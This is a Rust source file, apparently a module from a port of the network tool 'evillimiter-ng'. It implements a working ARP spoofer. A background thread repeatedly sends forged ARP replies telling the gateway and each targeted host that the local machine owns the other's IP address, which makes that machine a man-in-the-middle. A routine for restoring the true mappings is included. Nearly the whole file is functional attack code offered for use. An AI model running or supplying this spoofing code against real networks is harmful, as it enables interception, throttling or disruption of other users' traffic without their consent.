// Rust port of evillimiter-ng
// SPDX-License-Identifier: GPL-2.0-only
//
// Periodic ARP spoofing to position the machine as man-in-the-middle between
// targeted hosts and the gateway. Replaces networking/spoof.py.

use crate::globals::BROADCAST;
use crate::net::arp;
use crate::net::host::Host;
use pnet::datalink::NetworkInterface;
use pnet::packet::arp::ArpOperations;
use pnet::util::MacAddr;
use std::collections::HashMap;
use std::net::Ipv4Addr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

struct Shared {
    interface: NetworkInterface,
    gateway_ip: Ipv4Addr,
    gateway_mac: MacAddr,
    src_mac: MacAddr,
    interval: Duration,
    hosts: Mutex<HashMap<String, Arc<Host>>>,
    running: AtomicBool,
}

pub struct ArpSpoofer {
    shared: Arc<Shared>,
}

impl ArpSpoofer {
    pub fn new(interface: &str, gateway_ip: &str, gateway_mac: &str) -> ArpSpoofer {
        let iface = arp::interface_by_name(interface).expect("interface must exist");
        let src_mac = iface.mac.unwrap_or(MacAddr::zero());
        ArpSpoofer {
            shared: Arc::new(Shared {
                interface: iface,
                gateway_ip: gateway_ip.parse().unwrap_or(Ipv4Addr::UNSPECIFIED),
                gateway_mac: gateway_mac.parse().unwrap_or(MacAddr::zero()),
                src_mac,
                interval: Duration::from_secs(2),
                hosts: Mutex::new(HashMap::new()),
                running: AtomicBool::new(false),
            }),
        }
    }

    pub fn add(&self, host: &Arc<Host>) {
        self.shared
            .hosts
            .lock()
            .unwrap()
            .insert(host.ip.clone(), Arc::clone(host));
        host.set_spoofed(true);
    }

    pub fn remove(&self, host: &Arc<Host>, restore: bool) {
        self.shared.hosts.lock().unwrap().remove(&host.ip);
        if restore {
            self.restore(host);
        }
        host.set_spoofed(false);
    }

    pub fn start(&self) {
        self.shared.running.store(true, Ordering::SeqCst);
        let shared = Arc::clone(&self.shared);
        thread::Builder::new()
            .name("arp-spoofer".into())
            .spawn(move || Self::spoof_loop(shared))
            .expect("spawn spoofer thread");
    }

    pub fn stop(&self) {
        self.shared.running.store(false, Ordering::SeqCst);
    }

    fn spoof_loop(shared: Arc<Shared>) {
        let (mut tx, _rx) = match arp::open_channel(&shared.interface, None) {
            Ok(c) => c,
            Err(_) => return,
        };

        while shared.running.load(Ordering::SeqCst) {
            let hosts: Vec<Arc<Host>> =
                shared.hosts.lock().unwrap().values().cloned().collect();

            for host in hosts {
                if !shared.running.load(Ordering::SeqCst) {
                    return;
                }
                for frame in Self::spoofed_packets(&shared, &host) {
                    let _ = tx.send_to(&frame, None);
                }
            }
            thread::sleep(shared.interval);
        }
    }

    fn spoofed_packets(shared: &Shared, host: &Host) -> Vec<Vec<u8>> {
        let host_ip: Ipv4Addr = match host.ip.parse() {
            Ok(ip) => ip,
            Err(_) => return Vec::new(),
        };
        let host_mac: MacAddr = host.mac.parse().unwrap_or(MacAddr::zero());

        vec![
            // Tell the gateway that we own the host's IP.
            arp::build_arp(
                shared.gateway_mac,
                shared.src_mac,
                ArpOperations::Reply,
                shared.src_mac,
                host_ip,
                shared.gateway_mac,
                shared.gateway_ip,
            ),
            // Tell the host that we own the gateway's IP.
            arp::build_arp(
                host_mac,
                shared.src_mac,
                ArpOperations::Reply,
                shared.src_mac,
                shared.gateway_ip,
                host_mac,
                host_ip,
            ),
        ]
    }

    /// Restore correct ARP mappings for a host (gateway and host both learn the
    /// true addresses again). Sent three times, like the original.
    fn restore(&self, host: &Host) {
        let shared = &self.shared;
        let host_ip: Ipv4Addr = match host.ip.parse() {
            Ok(ip) => ip,
            Err(_) => return,
        };
        let host_mac: MacAddr = host.mac.parse().unwrap_or(MacAddr::zero());

        let packets = vec![
            arp::build_arp(
                BROADCAST,
                host_mac,
                ArpOperations::Reply,
                host_mac,
                host_ip,
                BROADCAST,
                shared.gateway_ip,
            ),
            arp::build_arp(
                BROADCAST,
                shared.gateway_mac,
                ArpOperations::Reply,
                shared.gateway_mac,
                shared.gateway_ip,
                BROADCAST,
                host_ip,
            ),
        ];

        if let Ok((mut tx, _rx)) = arp::open_channel(&shared.interface, None) {
            for frame in &packets {
                for _ in 0..3 {
                    let _ = tx.send_to(frame, None);
                }
            }
        }
    }
}
